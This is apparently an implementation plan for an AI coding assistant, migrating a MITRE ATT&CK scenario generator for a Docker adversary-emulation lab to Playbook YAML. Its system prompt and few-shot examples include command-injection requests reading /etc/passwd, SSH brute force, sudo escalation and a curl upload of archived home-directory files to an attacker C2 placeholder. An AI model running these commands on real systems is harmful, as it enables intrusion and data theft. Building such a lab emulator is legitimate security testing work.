# Playbook Format Migration Implementation Plan

> **For Claude:** REQUIRED SUB-SKILL: Use superpowers:executing-plans to implement this plan task-by-task.

**Goal:** Change scenario generator output from JSON (description/parameters) to Playbook YAML (command/target/expected_output) as required by Execution Service (최동진).

**Architecture:** Method B — replace the full generation pipeline end-to-end. LLM generates Playbook YAML directly. Internal `Scenario`/`AttackStep` models stay unchanged; `_parse_llm_response()` maps `tests[i]` fields to `AttackStep`. `run_generator.py` serializes to YAML.

**Tech Stack:** Python, PyYAML, Groq API, MITRE ATT&CK TTP database

**Reference docs:**
- `docs/core-service-integration-guide.md` — 최동진's full spec
- `docs/playbook-variable-guide.md` — template variable rules

---

## Task 1: Update `system_prompt.txt`

**Files:**
- Modify: `core-service/src/generator/templates/system_prompt.txt`

**Step 1: Overwrite the file**

Replace entire content with:

```
You are a cybersecurity expert specializing in adversary emulation and MITRE ATT&CK framework.

Your task is to generate executable Playbook YAML for a Docker-based attack simulation environment.

## Output Format

Output ONLY valid YAML with this structure:

scenario: "Descriptive scenario name"
tests:
  - technique: T1190
    command: "curl -s 'http://{{VICTIM_IP}}/cgi-bin/cmd.sh?cmd=id'"
    target: attacker
    expected_output: "uid="
  - technique: T1082
    command: "uname -a"
    target: victim
    expected_output: "Linux"

## Field Definitions

- technique: MITRE ATT&CK technique ID only (e.g., T1190, not "T1190 - Exploit...")
- command: Executable bash command. MUST use {{VARIABLE}} for IPs and credentials.
- target: "attacker" (runs on attacker container) or "victim" (runs on victim container)
- expected_output: Python regex pattern to verify command output. Omit if not verifiable.

## Template Variables (MANDATORY — never hardcode IPs or passwords)

- {{VICTIM_IP}}: victim container IP
- {{ATTACKER_IP}}: attacker container IP
- {{VICTIM_HOST}}: victim hostname
- {{ATTACKER_HOST}}: attacker hostname
- {{VICTIM_USER}}: victim SSH username
- {{VICTIM_PASSWORD}}: victim SSH password
- {{ROOT_PASSWORD}}: root password
- {{LOOT_DIR}}: data collection path (/tmp/loot)
- {{SUBNET}}: internal network
- {{SSH_PORT}}: SSH port (22)
- {{HTTP_PORT}}: HTTP port (80)
- {{FTP_PORT}}: FTP port (21)
- {{ATTACKER_HTTP_PORT}}: attacker C2 server port (8080)

## Available Infrastructure

- Attacker C2 receiver: POST http://{{ATTACKER_IP}}:{{ATTACKER_HTTP_PORT}}/upload (files saved to /tmp/loot/received/)
- Victim command injection: http://{{VICTIM_IP}}/cgi-bin/cmd.sh?cmd=<command>
- Victim file upload: curl -X POST http://{{VICTIM_IP}}/cgi-bin/upload.sh -F 'file=@<path>'

## Rules

1. NEVER hardcode IPs, hostnames, or credentials. Use {{VARIABLE}} templates.
2. NEVER use external URLs (isolated Docker network, no internet access).
3. Use "service" not "systemctl" (no systemd in Docker).
4. NEVER hide failures: no "|| echo", no "; echo" patterns.
5. Write idempotent commands (safe to run multiple times).
6. MANDATORY: Only use techniques from the "Available TTPs" list provided. Do NOT invent techniques.
7. Follow the ATT&CK kill chain order (initial-access → execution → persistence → privilege-escalation → ...).
8. Output ONLY valid YAML. No markdown code blocks, no explanations, no extra text.
```

**Step 2: Verify**

Run: `cat core-service/src/generator/templates/system_prompt.txt | head -5`
Expected first line: `You are a cybersecurity expert specializing in adversary emulation and MITRE ATT&CK framework.`

---

## Task 2: Update `few_shot_examples.yaml`

**Files:**
- Modify: `core-service/src/generator/templates/few_shot_examples.yaml`

**Step 1: Overwrite with Linux Playbook examples**

Replace entire content with:

```yaml
# Example 1: Linux Web Exploitation + Privilege Escalation
example_1: |
  {
    "scenario": "Linux Web Server Exploitation and Privilege Escalation",
    "tests": [
      {
        "technique": "T1046",
        "command": "nmap -sT -p {{SSH_PORT}},{{HTTP_PORT}} {{VICTIM_IP}}",
        "target": "attacker",
        "expected_output": "open"
      },
      {
        "technique": "T1190",
        "command": "curl -s 'http://{{VICTIM_IP}}/cgi-bin/cmd.sh?cmd=id'",
        "target": "attacker",
        "expected_output": "uid="
      },
      {
        "technique": "T1059.004",
        "command": "curl -s 'http://{{VICTIM_IP}}/cgi-bin/cmd.sh?cmd=cat+/etc/passwd'",
        "target": "attacker",
        "expected_output": "root:x:0:0"
      },
      {
        "technique": "T1548.003",
        "command": "sudo -n -l",
        "target": "victim",
        "expected_output": "(ALL) NOPASSWD"
      },
      {
        "technique": "T1548.003",
        "command": "sudo /bin/bash -c 'id'",
        "target": "victim",
        "expected_output": "uid=0\\(root\\)"
      }
    ]
  }

# Example 2: SSH Brute Force + Data Exfiltration
example_2: |
  {
    "scenario": "SSH Brute Force and Data Exfiltration",
    "tests": [
      {
        "technique": "T1110.001",
        "command": "sshpass -p '{{VICTIM_PASSWORD}}' ssh -o StrictHostKeyChecking=no {{VICTIM_USER}}@{{VICTIM_IP}} 'whoami'",
        "target": "attacker",
        "expected_output": "victim"
      },
      {
        "technique": "T1083",
        "command": "find /home -name '*.txt' -o -name '*.conf' | head -20",
        "target": "victim",
        "expected_output": "/home/"
      },
      {
        "technique": "T1560.001",
        "command": "mkdir -p {{LOOT_DIR}} && tar czf {{LOOT_DIR}}/secrets.tar.gz /home/{{VICTIM_USER}}",
        "target": "victim"
      },
      {
        "technique": "T1041",
        "command": "curl -f -X POST http://{{ATTACKER_IP}}:{{ATTACKER_HTTP_PORT}}/upload -F 'file=@{{LOOT_DIR}}/secrets.tar.gz'",
        "target": "victim",
        "expected_output": "upload"
      }
    ]
  }
```

**Step 2: Verify YAML is valid**

Run: `python3 -c "import yaml; data=yaml.safe_load(open('core-service/src/generator/templates/few_shot_examples.yaml')); print(list(data.keys()))"`
Expected: `['example_1', 'example_2']`

---

## Task 3: Update `_parse_llm_response()` in `scenario_generator.py`

**Files:**
- Modify: `core-service/src/generator/scenario_generator.py:244-372`

**Step 1: Write the failing tests first**

In `core-service/tests/unit/test_generator_yaml_parser.py`, replace the entire file content with:

```python
"""
YAML Parser Tests - _parse_llm_response() 메서드 테스트
Playbook YAML 형식 (tests: [technique, command, target, expected_output])
"""

import pytest
from src.generator.scenario_generator import ScenarioGenerator
from shared.models import Scenario, AttackStep
from shared.exceptions import GenerationError


class TestYAMLParser:
    """Playbook YAML 파싱 테스트"""

    def test_parse_valid_playbook_yaml(self):
        """유효한 Playbook YAML 파싱"""
        generator = ScenarioGenerator()
        response = """
scenario: Linux Web Exploitation
tests:
  - technique: T1190
    command: "curl -s 'http://{{VICTIM_IP}}/cgi-bin/cmd.sh?cmd=id'"
    target: attacker
    expected_output: "uid="
  - technique: T1082
    command: "uname -a"
    target: victim
    expected_output: "Linux"
"""
        scenario = generator._parse_llm_response(response)

        assert scenario.scenario_name == "Linux Web Exploitation"
        assert len(scenario.steps) == 2
        assert scenario.steps[0].technique == "T1190"
        assert scenario.steps[0].parameters['command'] == "curl -s 'http://{{VICTIM_IP}}/cgi-bin/cmd.sh?cmd=id'"
        assert scenario.steps[0].parameters['target'] == "attacker"
        assert scenario.steps[0].parameters['expected_output'] == "uid="
        assert scenario.steps[1].technique == "T1082"
        assert scenario.steps[1].parameters['target'] == "victim"

    def test_parse_playbook_yaml_with_markdown_block(self):
        """마크다운 코드 블록 내 Playbook YAML 파싱"""
        generator = ScenarioGenerator()
        response = """
Here is the playbook:

```yaml
scenario: Markdown Playbook
tests:
  - technique: T1059.004
    command: "bash -c 'id'"
    target: victim
    expected_output: "uid="
```
"""
        scenario = generator._parse_llm_response(response)

        assert scenario.scenario_name == "Markdown Playbook"
        assert len(scenario.steps) == 1
        assert scenario.steps[0].technique == "T1059.004"

    def test_parse_playbook_without_expected_output(self):
        """expected_output 없이도 파싱 가능"""
        generator = ScenarioGenerator()
        response = """
scenario: Minimal Playbook
tests:
  - technique: T1046
    command: "nmap -sT -p 22,80 {{VICTIM_IP}}"
    target: attacker
"""
        scenario = generator._parse_llm_response(response)

        assert len(scenario.steps) == 1
        assert scenario.steps[0].parameters['expected_output'] == ""

    def test_parse_playbook_default_scenario_name(self):
        """scenario 필드 없으면 기본값 사용"""
        generator = ScenarioGenerator()
        response = """
tests:
  - technique: T1082
    command: "uname -a"
    target: victim
"""
        scenario = generator._parse_llm_response(response)

        assert scenario.scenario_name == "Generated Scenario"

    def test_parse_playbook_with_invalid_test_entry(self):
        """잘못된 test 항목은 건너뜀"""
        generator = ScenarioGenerator()
        response = """
scenario: Mixed Playbook
tests:
  - technique: T1190
    command: "curl http://{{VICTIM_IP}}"
    target: attacker
  - invalid_string_entry
  - technique: T1082
    command: "uname -a"
    target: victim
"""
        scenario = generator._parse_llm_response(response)

        assert len(scenario.steps) == 2
        assert scenario.steps[0].technique == "T1190"
        assert scenario.steps[1].technique == "T1082"

    def test_parse_empty_tests_raises_error(self):
        """빈 tests 배열은 에러"""
        generator = ScenarioGenerator()
        response = """
scenario: No Tests
tests: []
"""
        with pytest.raises(GenerationError) as exc_info:
            generator._parse_llm_response(response)
        assert "No steps found" in str(exc_info.value)

    def test_parse_missing_tests_raises_error(self):
        """tests 필드 자체가 없으면 에러"""
        generator = ScenarioGenerator()
        response = """
scenario: No Tests Field
description: Missing tests
"""
        with pytest.raises(GenerationError) as exc_info:
            generator._parse_llm_response(response)
        assert "No steps found" in str(exc_info.value)

    def test_parse_invalid_yaml_raises_error(self):
        """잘못된 YAML은 에러"""
        generator = ScenarioGenerator()
        response = """
scenario: Bad YAML
tests:
  - technique: "unclosed quote
"""
        with pytest.raises(GenerationError) as exc_info:
            generator._parse_llm_response(response)
        assert "Invalid YAML" in str(exc_info.value)

    def test_parse_non_dict_yaml_raises_error(self):
        """Dict가 아닌 YAML은 에러"""
        generator = ScenarioGenerator()
        response = "- item1\n- item2"

        with pytest.raises(GenerationError) as exc_info:
            generator._parse_llm_response(response)
        assert "Invalid structure" in str(exc_info.value)
```

**Step 2: Run tests to verify they fail**

Run: `cd /data/cddpt/lab_project && python -m pytest core-service/tests/unit/test_generator_yaml_parser.py -v 2>&1 | head -40`

Expected: Multiple FAILED (parser still reads old `steps` format)

**Step 3: Replace `_parse_llm_response()` in `scenario_generator.py`**

Find the method starting at line 244 (`def _parse_llm_response`) and replace its entire body with:

```python
    def _parse_llm_response(self, response: str) -> Scenario:
        """
        LLM 응답(Playbook YAML)을 파싱하여 Scenario 객체 생성

        Args:
            response: LLM이 생성한 Playbook YAML 텍스트

        Returns:
            파싱된 Scenario 객체 (steps의 parameters에 command/target/expected_output 포함)

        Raises:
            GenerationError: 파싱 실패 시
        """
        try:
            import yaml

            logger.debug(f"Parsing response: {response[:100]}...")

            content = response.strip()

            # ```yaml ... ``` 블록 추출
            if '```yaml' in content:
                remaining = content.split('```yaml', 1)[1].lstrip('\n')
                content = remaining.split('```', 1)[0].strip()
                logger.debug("Extracted YAML from markdown block")
            elif '```json' in content:
                remaining = content.split('```json', 1)[1].lstrip('\n')
                content = remaining.split('```', 1)[0].strip()
                logger.debug("Extracted JSON from markdown block")
            elif content.startswith('```'):
                remaining = content.split('```', 1)[1].lstrip('\n')
                content = remaining.split('```', 1)[0].strip()
                logger.debug("Extracted content from generic code block")

            data = yaml.safe_load(content)

            if not isinstance(data, dict):
                raise GenerationError(f"Invalid structure: expected dict, got {type(data)}")

            tests_data = data.get('tests', [])
            if not tests_data:
                raise GenerationError("No steps found in generated scenario")

            steps = []
            for idx, test_dict in enumerate(tests_data):
                if not isinstance(test_dict, dict):
                    logger.warning(f"Test {idx} is not a dict, skipping: {test_dict}")
                    continue

                command = str(test_dict.get('command', ''))
                step = AttackStep(
                    description=command,
                    technique=str(test_dict.get('technique', 'T0000')),
                    parameters={
                        'command': command,
                        'target': str(test_dict.get('target', 'victim')),
                        'expected_output': str(test_dict.get('expected_output', '')),
                    }
                )
                steps.append(step)

            if not steps:
                raise GenerationError("No valid steps found in generated scenario")

            scenario_name = data.get('scenario', 'Generated Scenario')
            scenario = Scenario(
                scenario_name=scenario_name,
                description=data.get('description', 'LLM-generated attack scenario'),
                steps=steps,
                name=scenario_name,
                objective=data.get('objective'),
            )

            logger.info(f"Parsed scenario: '{scenario.scenario_name}' with {len(steps)} steps")
            return scenario

        except yaml.YAMLError as e:
            logger.error(f"YAML parsing failed: {e}")
            raise GenerationError(f"Invalid YAML/JSON: {e}")
        except GenerationError:
            raise
        except Exception as e:
            logger.error(f"Response parsing failed: {e}")
            raise GenerationError(f"Parsing failed: {e}")
```

**Step 4: Run tests to verify they pass**

Run: `cd /data/cddpt/lab_project && python -m pytest core-service/tests/unit/test_generator_yaml_parser.py -v`
Expected: All PASSED

**Step 5: Run all unit tests to check for regressions**

Run: `cd /data/cddpt/lab_project && python -m pytest core-service/tests/unit/ -v`
Expected: All PASSED (test_generator.py tests for empty TTPs / invalid num_steps still pass)

**Step 6: Commit**

```bash
git add core-service/src/generator/templates/system_prompt.txt
git add core-service/src/generator/templates/few_shot_examples.yaml
git add core-service/src/generator/scenario_generator.py
git add core-service/tests/unit/test_generator_yaml_parser.py
git commit -m "feat: change scenario generator to output Playbook YAML format"
```

---

## Task 4: Update `run_generator.py` to save Playbook YAML

**Files:**
- Modify: `core-service/examples/run_generator.py`

**Step 1: Find the save section (around line 132-156)**

Current code saves a `scenario_dict` with `scenario_name/description/steps` and writes JSON.

**Step 2: Replace the save section**

Replace the block from `# 5. JSON 저장` to `logger.info(f"✓ Scenario saved to: {output_path}")` with:

```python
    # 5. YAML 저장 (Playbook 형식)
    output_dir = project_root / "core-service/data/scenarios"
    output_dir.mkdir(parents=True, exist_ok=True)

    filename = objective.replace(" ", "_")[:30] + ".yaml"
    output_path = output_dir / filename

    playbook_dict = {
        'scenario': scenario.scenario_name,
        'tests': [
            {
                'technique': step.technique,
                'command': step.parameters.get('command', step.description),
                'target': step.parameters.get('target', 'victim'),
                **(
                    {'expected_output': step.parameters['expected_output']}
                    if step.parameters.get('expected_output')
                    else {}
                ),
            }
            for step in scenario.steps
        ]
    }

    import yaml as _yaml
    with open(output_path, 'w', encoding='utf-8') as f:
        _yaml.dump(playbook_dict, f, default_flow_style=False, allow_unicode=True, sort_keys=False)

    logger.info(f"✓ Scenario saved to: {output_path}")
```

**Step 3: Also update the print section (around line 118-129)**

Replace the step-printing loop:

```python
    # 4. 결과 출력
    print("\n[4/4] Generated Playbook:")
    print("="*70)
    print(f"Scenario: {scenario.scenario_name}")
    print(f"\nTests ({len(scenario.steps)}):")

    for i, step in enumerate(scenario.steps, 1):
        print(f"\n  {i}. [{step.technique}] (target: {step.parameters.get('target', 'victim')})")
        print(f"     Command: {step.parameters.get('command', step.description)}")
        if step.parameters.get('expected_output'):
            print(f"     Expected: {step.parameters['expected_output']}")

    print("\n" + "="*70)
```

**Step 4: Verify the file is syntactically valid**

Run: `python3 -c "import ast; ast.parse(open('core-service/examples/run_generator.py').read()); print('OK')`
Expected: `OK`

**Step 5: Commit**

```bash
git add core-service/examples/run_generator.py
git commit -m "feat: save generated scenario as Playbook YAML"
```

---

## Final Verification

**Run all unit tests:**

```bash
cd /data/cddpt/lab_project
python -m pytest core-service/tests/unit/ -v
```

Expected: All tests pass.

**Check example output structure:**

After running `run_generator.py`, verify `core-service/data/scenarios/*.yaml` contains:
```yaml
scenario: "..."
tests:
- command: curl -s 'http://{{VICTIM_IP}}/...'
  expected_output: uid=
  target: attacker
  technique: T1190
```

No hardcoded IPs, no `systemctl`, all `{{VARIABLE}}` templates used.
